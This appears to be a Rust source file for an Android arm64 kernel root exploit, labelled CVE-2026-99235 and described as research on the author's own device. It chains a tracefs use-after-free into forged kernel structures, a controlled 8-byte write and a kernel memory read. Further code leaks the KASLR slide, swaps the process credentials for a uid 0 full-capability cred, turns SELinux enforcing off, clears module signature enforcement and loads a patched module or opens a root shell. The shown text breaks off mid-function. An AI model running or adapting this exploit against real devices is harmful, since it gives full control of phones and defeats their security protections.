// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 Aoki-Shinshi

//! CVE-2026-99235 shell-only (uid 2000) local escalation on the author's own
//! Android arm64 test device (Android 17, kernel 6.12.58-android16-6-g142ddad31e60).
//! Authorized security research on a self-owned device.
//!
//! Chain:
//!   1. tracefs 0666: H1 named hist on power/suspend_resume, H2 hist on
//!      kmem/rss_stat with an onmatch synth action.  Deleting H1 frees its
//!      hist_trigger_data; deleting H2 makes unregister_field_var_hists()
//!      dereference the dangling H1->event_file.
//!   2. The freed 2024-byte slot is reclaimed with an AF_UNIX SOCK_DGRAM skb
//!      data buffer (1600 B payload -> kmalloc-2048).  The payload forges a
//!      struct trace_event_file, a trace_event_call whose class->reg is the
//!      real CFI-compatible trace_event_reg() (type hash 0xff9baec2), and a
//!      fake struct tracepoint.  tracepoint_remove_func() ->
//!      tracepoint_update_call() -> __static_call_update() performs one
//!      controlled 8-byte write: *(u64*)tp->static_call_key = tp->iterator.
//!   3. The slot is read back with the 99163 synth-string read (in-process,
//!      no forks) before any trigger: del_h2 is only issued when the forged
//!      file/call/tracepoint bytes are confirmed in place.
//!   4. init_task.tasks is walked to find our task_struct; the fake cred in
//!      the payload copies the shell cred's security/user/user_ns/ucounts/
//!      group_info and sets uid/gid 0 + full caps.
//!   5. Fires (one 8-byte write each):
//!        A: ok_to_free_tracepoints = 0   (release_probes parks payloads)
//!        E: selinux_state.enforcing = 0  (permissive for module_load)
//!        B: task->real_cred = fake cred
//!        C: task->cred      = fake cred  (uid 0, CAP_SYS_MODULE)
//!        R: selinux_state.enforcing = 1  (restore after finit_module)
//!      finit_module(hb-manager-patched.ko) is called with a pre-opened fd.
//!
//! Usage: cve99235 <slide_hex|auto> [maxwalk]
//! Env:   CVE99235_KO overrides the manager LKO path (default below).
//!        CVE99235_MODE=root runs the credential chain and proves uid 0
//!        without loading a module; CVE99235_MODE=shell keeps the fake creds
//!        and execs /system/bin/sh (SELinux left permissive, fds kept open).
//!        CVE99235_PROFILE selects a strict per-kernel link profile;
//!        CVE99235_RELEASE supplies the exact release used for its check.
//!        With neither profile variable, the 6.6.139 target links are used.
//! Exit: 64 normally; 64+errno if finit_module failed; 70 if the KO is
//!       missing; 78 for a profile/release error (both refuse before writes).

mod profile;
mod evdev;
mod hid;
mod uhid;
mod kaslr_leak;

use profile::Profile;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::os::unix::io::AsRawFd;
use std::os::unix::net::UnixDatagram;

/* ---------------- constants (structure offsets remain BTF-verified) -------- */
const TR: &str = "/sys/kernel/tracing";
const POW: &str = "/sys/kernel/tracing/events/power/suspend_resume/trigger";
const RSS: &str = "/sys/kernel/tracing/events/kmem/rss_stat/trigger";
const SYN: &str = "/sys/kernel/tracing/synthetic_events";
const TRACE: &str = "/sys/kernel/tracing/trace";
const ENABLE: &str = "/sys/kernel/tracing/events/kmem/rss_stat/enable";
const TON: &str = "/sys/kernel/tracing/tracing_on";
const KO: &str = "/data/local/tmp/hb-manager-patched.ko";

const CAPFULL: u64 = 0x1ff_ffffffff;

const KEV: &str = "hbv";

extern "C" {
    fn mmap(addr: *mut u8, len: usize, prot: i32, flags: i32, fd: i32, off: i64) -> *mut u8;
    fn munmap(addr: *mut u8, len: usize) -> i32;
    fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u8) -> i32;
    fn setsockopt(fd: i32, level: i32, name: i32, val: *const i32, len: u32) -> i32;
    fn fork() -> i32;
    fn setsid() -> i32;
    fn dup2(old: i32, new: i32) -> i32;
    fn pause() -> i32;
    fn fcntl(fd: i32, cmd: i32, arg: i32) -> i32;
    fn _exit(code: i32) -> !;
    fn syscall(num: i64, ...) -> i64;
}

/// Parse a runtime address out of /proc/kallsyms.  On a userdebug Android
/// build (ro.debuggable=1, kptr_restrict=0) the shell can read it; on a user
/// build the addresses come back as zero and the caller must supply the slide.
fn kallsyms_address(name: &str) -> Result<Option<u64>, String> {
    let data =
        fs::read_to_string("/proc/kallsyms").map_err(|e| format!("/proc/kallsyms: {e}"))?;
    for line in data.lines() {
        let mut it = line.split_whitespace();
        let (addr, kind, sym) = match (it.next(), it.next(), it.next()) {
            (Some(a), Some(k), Some(s)) => (a, k, s),
            _ => continue,
        };
        if sym == name {
            let _ = kind;
            let value = u64::from_str_radix(addr, 16)
                .map_err(|e| format!("kallsyms {name}: bad address {addr}: {e}"))?;
            return Ok(Some(value));
        }
    }
    Ok(None)
}

/// Read one link-time address from a full symbol table (`NAME 0xADDR`, or
/// the three-column /proc form `0xADDR T NAME`).  Only the full table is a
/// source here: offsets never come from a chain profile.
fn table_symbol(path: &str, want: &str) -> Option<u64> {
    let data = fs::read_to_string(path).ok()?;
    for line in data.lines() {
        let mut it = line.split_whitespace();
        let a = it.next()?;
        let b = it.next();
        let c = it.next();
        let (name, addr) = match (b, c) {
            (Some(_), Some(name)) => (name, a),
            (Some(addr), None) => (a, addr),
            _ => continue,
        };
        if name == want {
            let v = u64::from_str_radix(addr.trim_start_matches("0x"), 16).ok()?;
            if v != 0 { return Some(v); }
        }
    }
    None
}

fn full_symbol(want: &str) -> Option<u64> {
    for var in ["EXTRACTKIT_SYMS", "CVE99235_SYMS"] {
        if let Ok(path) = std::env::var(var) {
            if !path.trim().is_empty() {
                if let Some(v) = table_symbol(path.trim(), want) { return Some(v); }
            }
        }
    }
    None
}

/// slide = runtime(init_task) - link(init_task); every kernel symbol moves by
/// the same KASLR offset on arm64.  `_text` is the fallback.
fn derive_slide(profile: &Profile) -> Result<u64, String> {
    const TEXT_LINK: u64 = 0xffffffc0_80000000;
    if let Ok(Some(runtime)) = kallsyms_address("init_task") {
        if runtime != 0 {
            let link = full_symbol("init_task").unwrap_or(profile.init_task);
            eprintln!("[kaslr] source=kallsyms init_task=0x{runtime:x} link=0x{link:x}");
            return Ok(runtime.wrapping_sub(link));
        }
    }
    if let Ok(Some(runtime)) = kallsyms_address("_text") {
        if runtime != 0 {
            eprintln!("[kaslr] source=kallsyms _text=0x{runtime:x}");
            return Ok(runtime.wrapping_sub(TEXT_LINK));
        }
    }
    /* Own EK-99235 path: a UHID Wacom word oracle leaks the shuffled
     * uhid_device_add_worker address.  Its link address comes from the full
     * table; only struct-layout constants selected by the running release
     * remain in this engine. */
    if let Some(link) = full_symbol("uhid_device_add_worker") {
        if profile.release.contains("6.18.") {
            if let Ok((s, u, text)) = kaslr_leak::kaslr_slide(link, 0x1170, 0x50, 0x23f0) {
                eprintln!("[kaslr] source=own-uhid worker=0x{text:x} heap=0x{u:x} slide=0x{s:x}");
                return Ok(s);
            }
        } else if let Ok((s, u, text)) = kaslr_leak::kaslr_slide(link, 0x1178, 0x58, 0x2400) {
            eprintln!("[kaslr] source=own-uhid worker=0x{text:x} heap=0x{u:x} slide=0x{s:x}");
            return Ok(s);
        }
    }
    /* user build: /proc/kallsyms is 0400 root.  Leak a text pointer through
     * the rss_stat `stacktrace` trigger and the readable trace_pipe_raw. */
    if profile.release == profile::RELEASE_TARGET {
        if let Ok(slide) = leak_slide_from_stacktrace() {
            eprintln!("stacktrace slide=0x{slide:x}");
            return Ok(slide);
        }
    }
    Err("kallsyms unreadable/zeroed and stacktrace leak failed; pass the slide explicitly"
        .to_string())
}

const SIG_PARAM: &str = "/sys/module/module/parameters/sig_enforce";

fn sig_param() -> Result<Option<i32>, String> {
    match fs::read_to_string(SIG_PARAM) {
        Ok(s) => s.trim().parse::<i32>().map(Some).map_err(|e| format!("{SIG_PARAM}: {e}")),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(format!("{SIG_PARAM}: {e}")),
    }
}

/// Clear module.sig_enforce in EK-99235's own uid-0/permissive window.
/// Address provenance is the full symbol table (link address) or
/// /proc/kallsyms (runtime address), never a chain profile.  The write is
/// this engine's own H2 synthetic-action 8-byte store, preserving the seven
/// neighbouring bytes.  sysfs is tried first; readback is mandatory.
fn self_clear_sig_enforce(ctx: &Ctx, old: &OldCred, maxwalk: usize) -> Result<(), String> {
    let target = if let Some(link) = full_symbol("sig_enforce") {
        link.wrapping_add(ctx.slide)
    } else if let Ok(Some(runtime)) = kallsyms_address("sig_enforce") {
        if runtime != 0 { runtime } else {
            eprintln!("SIGCLEAR=skipped_no_symbol");
            return Ok(());
        }
    } else {
        eprintln!("SIGCLEAR=skipped_no_symbol");
        return Ok(());
    };
    let cur = match sig_param()? {
        None => { eprintln!("SIGCLEAR=skipped_absent target=0x{target:x}"); return Ok(()); }
        Some(0) => { eprintln!("SIGCLEAR=already_zero target=0x{target:x}"); return Ok(()); }
        Some(v) => v,
    };
    eprintln!("sig_enforce={cur} target=0x{target:x}");
    if fs::write(SIG_PARAM, "0\n").is_ok() && sig_param().ok().flatten() == Some(0) {
        eprintln!("SIGCLEAR=off_sysfs target=0x{target:x} readback=0");
        return Ok(());
    }
    if (target & 7) != 0 {
        return Err(format!("sig_enforce target 0x{target:x} is not 8-byte aligned"));
    }
    let word = kr64(target).map_err(|e| format!("sig_enforce read target 0x{target:x}: {e}"))?;
    let keep = word & !0xffu64;
    eprintln!("sigclear: self h2 write target=0x{target:x} old=0x{word:016x} new=0x{keep:016x}");
    let p = do_prep(ctx, old, "h2s", target, VKind::Fixed(keep), false, maxwalk)
        .map_err(|e| format!("sig_enforce prep: {e}"))?;
    do_fire(&p);
    std::thread::sleep(std::time::Duration::from_millis(2));
    match sig_param()? {
        Some(0) => { eprintln!("SIGCLEAR=off_primitive target=0x{target:x} readback=0"); Ok(()) }
        other => Err(format!("sig_enforce readback={other:?} after own primitive write")),
    }
}

/* Link-time anchors for the stacktrace leak (6.6.139 target build):
 *   __traceiter_rss_stat+0x54  - return address after `blr` to the probe
 *   mm_trace_rss_stat+0x70     - return address after `bl __traceiter_rss_stat`
 *   trace_event_raw_event_rss_stat - caller[0] must fall inside this function
 */
const RET_ITER: u64 = 0xffffffc0_80727254;
const RET_MM: u64 = 0xffffffc0_80093490;
const RAW_EVENT_START: u64 = 0xffffffc0_802cfe80;
const TEXT_LO: u64 = 0xffffffc0_80000000;
const TEXT_HI: u64 = 0xffffffc0_82500000;

/// Walk one ring-buffer page and return the caller[] arrays of TRACE_STACK
/// records (type 4).
fn parse_stack_page(buf: &[u8], base: usize) -> Vec<Vec<u64>> {
    let mut out = Vec::new();
    if base + 16 > buf.len() {
        return out;
    }
    let commit = u64::from_le_bytes(buf[base + 8..base + 16].try_into().unwrap()) as usize;
    let mut o = base + 16;
    let end = (base + 16 + commit).min(base + 4096).min(buf.len());
    while o + 4 <= end {
        let hdr = u32::from_le_bytes(buf[o..o + 4].try_into().unwrap());
        let tl = (hdr & 31) as usize;
        let total;
        let data;
        if tl == 29 {
            if o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
            data = false;
        } else if tl == 30 || tl == 31 {
            total = 8;
            data = false;
        } else if tl == 0 {
            if o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
            data = true;
        } else {
            total = 4 + tl * 4;
            data = true;
        }
        let p = o + if tl == 0 { 8 } else { 4 };
        let pend = o + total;
        if pend > end || total < 4 {
            break;
        }
        if data && p + 12 <= pend {
            let typ = u16::from_le_bytes(buf[p..p + 2].try_into().unwrap());
            if typ == 4 {
                let n = u32::from_le_bytes(buf[p + 8..p + 12].try_into().unwrap()) as usize;
                if n > 0 && n <= 32 && p + 16 + 8 * n <= pend {
                    let mut calls = Vec::with_capacity(n);
                    for i in 0..n {
                        let q = p + 16 + 8 * i;
                        calls.push(u64::from_le_bytes(buf[q..q + 8].try_into().unwrap()));
                    }
                    out.push(calls);
                }
            }
        }
        o += total;
    }
    out
}

fn leak_slide_from_stacktrace() -> Result<u64, String> {
    use std::collections::BTreeMap;
    let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
    let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();
    wf(TON, "0\n");
    wf(ENABLE, "0\n");
    wf(RSS, "!stacktrace");
    wf_ok(RSS, "stacktrace").map_err(|_| "rss_stat stacktrace trigger failed".to_string())?;
    wf_trunc(TRACE, "");
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    for _ in 0..16 {
        fire_page();
    }
    wf(ENABLE, "0\n");
    wf(TON, "0\n");

    let mut votes: BTreeMap<u64, usize> = BTreeMap::new();
    for cpu in 0..8 {
        let buf = read_raw_cpu(cpu);
        let mut base = 0;
        while base + 4096 <= buf.len() {
            for calls in parse_stack_page(&buf, base) {
                if calls.len() < 4 {
                    continue;
                }
                for i in 1..calls.len() {
                    for ret in [RET_ITER, RET_MM] {
                        let s = calls[i].wrapping_sub(ret);
                        if s == 0 || (s & 0x1f_ffff) != 0 {
                            continue;
                        }
                        let l0 = calls[0].wrapping_sub(s);
                        if l0 < RAW_EVENT_START || l0 > RAW_EVENT_START + 0x2000 {
                            continue;
                        }
                        let inimg = calls
                            .iter()
                            .filter(|&&c| {
                                let l = c.wrapping_sub(s);
                                l >= TEXT_LO && l < TEXT_HI
                            })
                            .count();
                        if inimg >= calls.len().saturating_sub(2) && inimg >= 6 {
                            *votes.entry(s).or_insert(0) += 1;
                        }
                    }
                }
            }
            base += 4096;
        }
    }
    wf(RSS, "!stacktrace");
    if !saved_en.is_empty() {
        wf(ENABLE, &format!("{saved_en}\n"));
    }
    if !saved_ton.is_empty() {
        wf(TON, &format!("{saved_ton}\n"));
    }
    votes
        .into_iter()
        .max_by_key(|(_, n)| *n)
        .map(|(s, _)| s)
        .ok_or_else(|| "no stacktrace slide candidate".to_string())
}

struct Ctx {
    slide: u64,
    profile: Profile,
}
impl Ctx {
    fn rt(&self, link: u64) -> u64 {
        link.wrapping_add(self.slide)
    }
    fn te_reg(&self) -> u64 {
        self.rt(self.profile.trace_event_reg)
    }
    fn global(&self) -> u64 {
        self.rt(self.profile.global_trace)
    }
    fn named(&self) -> u64 {
        self.rt(self.profile.named_triggers)
    }
    fn thcmd(&self) -> u64 {
        self.rt(self.profile.trigger_hist_cmd)
    }
    fn init_task(&self) -> u64 {
        self.rt(self.profile.init_task)
    }
    fn oktf(&self) -> u64 {
        self.rt(self.profile.ok_to_free_tracepoints)
    }
    fn selinux(&self) -> u64 {
        self.rt(self.profile.selinux_state)
    }
}

/* ---------------- tracefs helpers ---------------- */
fn wf(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new().write(true).open(path) {
        let _ = f.write_all(s.as_bytes());
    }
}
fn wf_trunc(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new()
        .write(true)
        .custom_flags(0x200 /* O_TRUNC */)
        .open(path)
    {
        let _ = f.write_all(s.as_bytes());
    }
}
fn rf(path: &str) -> Vec<u8> {
    fs::read(path).unwrap_or_default()
}

fn pin_cpu(cpu: usize) {
    let mut mask = [0u8; 128];
    mask[cpu / 8] |= 1 << (cpu % 8);
    unsafe {
        sched_setaffinity(0, mask.len(), mask.as_ptr());
    }
}

fn fire_page() {
    unsafe {
        let p = mmap(std::ptr::null_mut(), 0x1000, 1 | 2, 0x02 | 0x20, -1, 0);
        if p as isize != -1 {
            *p = 1;
            munmap(p, 0x1000);
        }
    }
}

/* ---------------- 99163 kernel read, in-process (no forks) ---------------- */
fn kr_batch(addrs: &[u64; 9]) -> Result<[Vec<u8>; 9], String> {
    let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
    let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();

    wf(SYN, "!hbv");
    wf(
        SYN,
        "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 \
         char[] s5 char[] s6 char[] s7 char[] s8",
    );
    wf(RSS, "enable_event:synthetic:hbv");
    let mut hist = String::from("hist:keys=common_pid");
    for (i, a) in addrs.iter().enumerate() {
        hist.push_str(&format!(":p{i}=0x{a:x}"));
    }
    hist.push_str(":onmatch(kmem.rss_stat).hbv(");
    for i in 0..9 {
        hist.push_str(&format!("{}$p{i}", if i == 0 { "" } else { "," }));
    }
    hist.push_str(&format!(") if common_pid == {}", std::process::id()));
    wf(RSS, &hist);

    wf_trunc(TRACE, "");
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");

    let data = rf(TRACE);
    let marker = b"hbv: ";
    let mut out: Option<[Vec<u8>; 9]> = None;
    if let Some(pos) = data.windows(marker.len()).rposition(|w| w == marker) {
        let line = &data[pos + marker.len()..];
        let mut fields: [Vec<u8>; 9] = Default::default();
        let mut ok = true;
        if line.starts_with(b"s0=") {
            let mut p = 3usize;
            for i in 0..9 {
                let end;
                if i < 8 {
                    let sep = format!(" s{}=", i + 1);
                    match line[p..]
                        .windows(sep.len())
                        .position(|w| w == sep.as_bytes())
                    {
                        Some(q) => {
                            end = p + q;
                            fields[i] = line[p..end].to_vec();
                            p = end + sep.len();
                        }
                        None => {
                            ok = false;
                            break;
                        }
                    }
                } else {
                    end = line[p..]
                        .iter()
                        .position(|&b| b == b'\n')
                        .map(|q| p + q)
                        .unwrap_or(line.len());
                    fields[i] = line[p..end].to_vec();
                }
            }
        } else {
            ok = false;
        }
        if ok {
            out = Some(fields);
        }
    }

    /* cleanup: remove triggers, disable the synth tracepoint, remove event */
    wf(RSS, "!enable_event:synthetic:hbv");
    wf(RSS, &format!("!{hist}"));
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    wf(RSS, "disable_event:synthetic:hbv");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");
    wf(RSS, "!disable_event:synthetic:hbv");
    wf(SYN, "!hbv");
    if !saved_en.is_empty() {
        wf(ENABLE, &format!("{saved_en}\n"));
    }
    if !saved_ton.is_empty() {
        wf(TON, &format!("{saved_ton}\n"));
    }

    out.ok_or_else(|| "no hbv event".to_string())
}

fn kr64(a: u64) -> Result<u64, String> {
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = a.wrapping_add(i as u64);
    }
    let mut last = String::new();
    for _ in 0..4 {
        match kr_batch(&addrs) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                return Ok(v);
            }
            Err(e) => {
                last = e;
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
        }
    }
    Err(last)
}

fn compare_window(v0: u64, v1: u8, s: &[Vec<u8>; 9]) -> bool {
    let mut exp = [0u8; 9];
    exp[..8].copy_from_slice(&v0.to_le_bytes());
    exp[8] = v1;
    for i in 0..9 {
        let rest = &exp[i..];
        let actual = &s[i];
        if let Some(z) = rest.iter().position(|&b| b == 0) {
            if actual.len() != z || actual[..z] != rest[..z] {
                return false;
            }
        } else if actual.len() < rest.len() || actual[..rest.len()] != *rest {
            return false;
        }
    }
    true
}

/// verify a 9-byte window at T (v0 at T-8, v1 at T)
fn kv(t: u64, v0: u64, v1: u8) -> bool {
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = t.wrapping_sub(8).wrapping_add(i as u64);
    }
    for _ in 0..4 {
        if let Ok(s) = kr_batch(&addrs) {
            return compare_window(v0, v1, &s);
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    false
}

fn kvp(tag: &str, t: u64, v0: u64, v1: u8) -> bool {
    let r = kv(t, v0, v1);
    eprint!(" {tag}={}", r as u8);
    r
}

/* ---------------- payload ---------------- */
#[derive(Clone, Copy, Default)]
struct OldCred {
    ptr: u64,
    security: u64,
    user: u64,
    user_ns: u64,
    ucounts: u64,
    group: u64,
}

fn p64(b: &mut [u8], off: usize, v: u64) {
    b[off..off + 8].copy_from_slice(&v.to_le_bytes());
}
fn p32(b: &mut [u8], off: usize, v: u32) {
    b[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn build_payload(
    ctx: &Ctx,
    pay: u64,
    h3t: u64,
    t: u64,
    v: u64,
    old: &OldCred,
    with_cred: bool,
) -> Vec<u8> {
    let mut b = vec![0u8; 1600];
    let g = ctx.global();
    let k = &ctx.profile;
    p64(&mut b, k.htd_file as usize, pay + 0x100); /* kernel field offset follows the target profile */
    /* fake trace_event_file @0x100, fields follow target BTF offsets */
    p64(&mut b, 0x100 + k.tef_call as usize, pay + 0x200);
    p64(&mut b, 0x100 + k.tef_tr as usize, g);
    p64(&mut b, 0x100 + k.tef_triggers as usize, h3t + k.evd_list);
    p64(&mut b, 0x100 + k.tef_triggers as usize + 8, h3t + k.evd_list);
    /* Member byte offsets below are from the target BTF profile. */
    p32(&mut b, 0x100 + k.tef_flags as usize, 0x41); /* ENABLED|SOFT_DISABLED */
    p32(&mut b, 0x100 + k.tef_sm_ref as usize, 1); /* sm_ref */
    p32(&mut b, 0x100 + k.tef_tm_ref as usize, 1); /* tm_ref */
    /* fake trace_event_call @0x200 */
    p64(&mut b, 0x200 + k.tec_class as usize, pay + 0x300);
    p64(&mut b, 0x200 + k.tec_tp as usize, pay + 0x580);
    p32(&mut b, 0x200 + k.tec_flags as usize, 0x10); /* TRACE_EVENT_FL_TRACEPOINT */
    /* fake class @0x300 */
    p64(&mut b, 0x300 + k.tclass_system as usize, pay + 0x540); /* system "zzz" */
    p64(&mut b, 0x300 + k.tclass_probe as usize, pay + 0x5F0); /* probe */
    p64(&mut b, 0x300 + k.tclass_reg as usize, ctx.te_reg()); /* reg */
    p64(&mut b, 0x300 + k.tclass_fields as usize, pay + 0x3A0); /* fields list */
    p64(&mut b, 0x300 + k.tclass_fields as usize + 8, pay + 0x3A0);
    /* fake ftrace_event_field "val" @0x3A0 */
    p64(&mut b, 0x3A0 + k.fef_link as usize, pay + 0x330);
    p64(&mut b, 0x3A0 + k.fef_link as usize + 8, pay + 0x330);
    p64(&mut b, 0x3A0 + k.fef_name as usize, pay + 0x560); /* name "val" */
    p64(&mut b, 0x3A0 + k.fef_type as usize, pay + 0x570); /* type "int" */
    p32(&mut b, 0x3A0 + k.fef_filter_type as usize, 0);
    p32(&mut b, 0x3A0 + k.fef_offset as usize, 16);
    p32(&mut b, 0x3A0 + k.fef_size as usize, 4);
    p32(&mut b, 0x3A0 + k.fef_is_signed as usize, 1);
    /* 5.15's ftrace_event_field has no len member; zero-initialization is the value. */
    if let Some(off) = k.fef_len { p32(&mut b, 0x3A0 + off as usize, 0); }
    /* fake tracepoint @0x580 */
    p64(&mut b, 0x580 + k.tp_name as usize, pay + 0x520); /* name "qqq" */
    p64(&mut b, 0x580 + k.tp_static_call_key as usize, t); /* static_call_key */
    p64(&mut b, 0x580 + k.tp_iterator as usize, v); /* iterator */
    p64(&mut b, 0x580 + k.tp_funcs as usize, pay + 0x10); /* funcs array */
    /* fake funcs array @0x10 */
    p64(&mut b, 0x010 + k.tpf_func as usize, pay + 0x5F0);
    p64(&mut b, 0x010 + k.tpf_data as usize, pay + 0x100);
    p32(&mut b, 0x010 + k.tpf_prio as usize, 0);
    p64(&mut b, 0x010 + k.tpf_stride as usize, 0);
    b[0x520..0x524].copy_from_slice(b"qqq\0");
    b[0x540..0x544].copy_from_slice(b"zzz\0");
    b[0x560..0x564].copy_from_slice(b"val\0");
    b[0x570..0x574].copy_from_slice(b"int\0");
    if with_cred {
        let co = ctx.profile.cred_off as usize;
        let p = &ctx.profile;
        p64(&mut b, co + p.cred_usage as usize, 4);
        p64(&mut b, co + p.cred_cap_inh as usize, CAPFULL);
        p64(&mut b, co + p.cred_cap_perm as usize, CAPFULL);
        p64(&mut b, co + p.cred_cap_eff as usize, CAPFULL);
        p64(&mut b, co + p.cred_cap_bset as usize, CAPFULL);
        p64(&mut b, co + p.cred_cap_amb as usize, CAPFULL);
        p64(&mut b, co + p.cred_security as usize, old.security);
        p64(&mut b, co + p.cred_user as usize, old.user);
        p64(&mut b, co + p.cred_user_ns as usize, old.user_ns);
        p64(&mut b, co + p.cred_ucounts as usize, old.ucounts);
        p64(&mut b, co + p.cred_group as usize, old.group);
    }
    b
}

fn verify_slot(
    ctx: &Ctx,
    pay: u64,
    h3t: u64,
    t: u64,
    v: u64,
    old: &OldCred,
    with_cred: bool,
) -> bool {
    let g = ctx.global();
    let mut ok = true;
    let k = &ctx.profile;
    ok &= kvp("ef", pay + k.htd_file + 8, pay + 0x100, 0);
    ok &= kvp("call", pay + 0x100 + k.tef_call + 8, pay + 0x200, 0);
    ok &= kvp("tr", pay + 0x100 + k.tef_tr + 8, g, 0);
    ok &= kvp(
        "trig",
        pay + 0x100 + k.tef_triggers + 8,
        h3t + ctx.profile.evd_list,
        ((h3t + ctx.profile.evd_list) & 0xff) as u8,
    );
    ok &= kvp("tef_flags", pay + 0x100 + k.tef_flags + 8, 0x41, 0);
    ok &= kvp("tef_smref", pay + 0x100 + k.tef_sm_ref + 8, 0x0000_0001_0000_0001, 0);
    ok &= kvp("tef_tmref", pay + 0x100 + k.tef_tm_ref + 8, 1, 0);
    ok &= kvp("tp", pay + 0x200 + k.tec_tp + 8, pay + 0x580, 0);
    ok &= kvp("flag", pay + 0x200 + k.tec_flags + 8, 0x10, 0);
    ok &= kvp("probe", pay + 0x300 + k.tclass_probe + 8, pay + 0x5F0, 0);
    ok &= kvp("reg", pay + 0x300 + k.tclass_reg + 8, ctx.te_reg(), 0);
    ok &= kvp("fields", pay + 0x300 + k.tclass_fields + 8, pay + 0x3A0, ((pay + 0x3A0) & 0xff) as u8);
    ok &= kvp("field_link", pay + 0x3A0 + k.fef_link + 8, pay + 0x330, ((pay + 0x330) & 0xff) as u8);
    ok &= kvp("field_name", pay + 0x3A0 + k.fef_name + 8, pay + 0x560, ((pay + 0x570) & 0xff) as u8);
    ok &= kvp("field_type", pay + 0x3A0 + k.fef_type + 8, pay + 0x570, 0);
    ok &= kvp("field_offset_size", pay + 0x3A0 + k.fef_offset + 8, 16 | (4u64 << 32), 1);
    ok &= kvp("field_signed", pay + 0x3A0 + k.fef_is_signed + 8, 1, 0);
    ok &= kvp("tpname", pay + 0x580 + k.tp_name + 8, pay + 0x520, 0);
    ok &= kvp("sckey", pay + 0x580 + k.tp_static_call_key + 8, t, 0);
    ok &= kvp("iter", pay + 0x580 + k.tp_iterator + 8, v, 0);
    ok &= kvp("funcs", pay + 0x580 + k.tp_funcs + 8, pay + 0x10, 0);
    ok &= kvp("arr", pay + 0x10 + k.tpf_func + 8, pay + 0x5F0, ((pay + 0x100) & 0xff) as u8);
    ok &= kvp("arr_data", pay + 0x10 + k.tpf_data + 8, pay + 0x100, 0);
    ok &= kvp("arr_stride", pay + 0x10 + k.tpf_stride + 8, 0, 0);
    if with_cred {
        let p = &ctx.profile;
        let co = pay + p.cred_off;
        ok &= kvp("usage", co + p.cred_usage + 8, 4, 0);
        ok &= kvp("uid", co + p.cred_uid + 8, 0, 0);
        ok &= kvp("gid", co + p.cred_gid + 8, 0, 0);
        ok &= kvp("suid", co + p.cred_suid + 8, 0, 0);
        ok &= kvp("sgid", co + p.cred_sgid + 8, 0, 0);
        ok &= kvp("euid", co + p.cred_euid + 8, 0, 0);
        ok &= kvp("egid", co + p.cred_egid + 8, 0, 0);
        ok &= kvp("fsuid", co + p.cred_fsuid + 8, 0, 0);
        ok &= kvp("fsgid", co + p.cred_fsgid + 8, 0, 0);
        ok &= kvp("capperm", co + p.cred_cap_perm + 8, CAPFULL, 0xff);
        ok &= kvp("capeff", co + p.cred_cap_eff + 8, CAPFULL, 0xff);
        ok &= kvp("sec", co + p.cred_security + 8, old.security, (old.user & 0xff) as u8);
        ok &= kvp("user", co + p.cred_user + 8, old.user, (old.user_ns & 0xff) as u8);
        ok &= kvp("ns", co + p.cred_user_ns + 8, old.user_ns, (old.ucounts & 0xff) as u8);
        ok &= kvp("ucounts", co + p.cred_ucounts + 8, old.ucounts, (old.group & 0xff) as u8);
        ok &= kvp("grp", co + p.cred_group + 8, old.group, 0);
    }
    eprintln!();
    ok
}

/* ---------------- walks ---------------- */
fn named_h1(ctx: &Ctx) -> Result<u64, String> {
    let head = ctx.named();
    let mut node = kr64(head)?;
    for _ in 0..24 {
        if node == head || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(ctx.profile.evd_named);
        let namep = kr64(td + ctx.profile.evd_name)?;
        if namep == 0 {
            return Err("named trigger without name".into());
        }
        let mut addrs = [0u64; 9];
        for (i, x) in addrs.iter_mut().enumerate() {
            *x = namep.wrapping_add(i as u64);
        }
        let s = kr_batch(&addrs)?;
        let name: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
        if name.starts_with(b"name=h1x") && kr64(td + ctx.profile.evd_cmdops)? == ctx.thcmd() {
            return kr64(td + ctx.profile.evd_priv);
        }
        node = kr64(td + ctx.profile.evd_named)?;
    }
    Err("h1 named trigger not found".into())
}

fn find_fpower(ctx: &Ctx, pay: u64) -> Result<u64, String> {
    let fp = kr64(pay + ctx.profile.htd_file)?;
    if (fp >> 48) != 0xffff {
        return Err("bad F_power".into());
    }
    let call = kr64(fp + ctx.profile.tef_call)?;
    let class = kr64(call + ctx.profile.tec_class)?;
    let sysp = kr64(class + ctx.profile.tclass_system)?;
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = sysp.wrapping_add(i as u64);
    }
    let s = kr_batch(&addrs)?;
    let sys: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
    if !sys.starts_with(b"power") {
        return Err("F_power system mismatch".into());
    }
    Ok(fp)
}

fn find_h3(ctx: &Ctx, fp: u64, pay: u64) -> Result<u64, String> {
    let h = fp + ctx.profile.tef_triggers;
    let mut node = kr64(h + 8)?; /* tail */
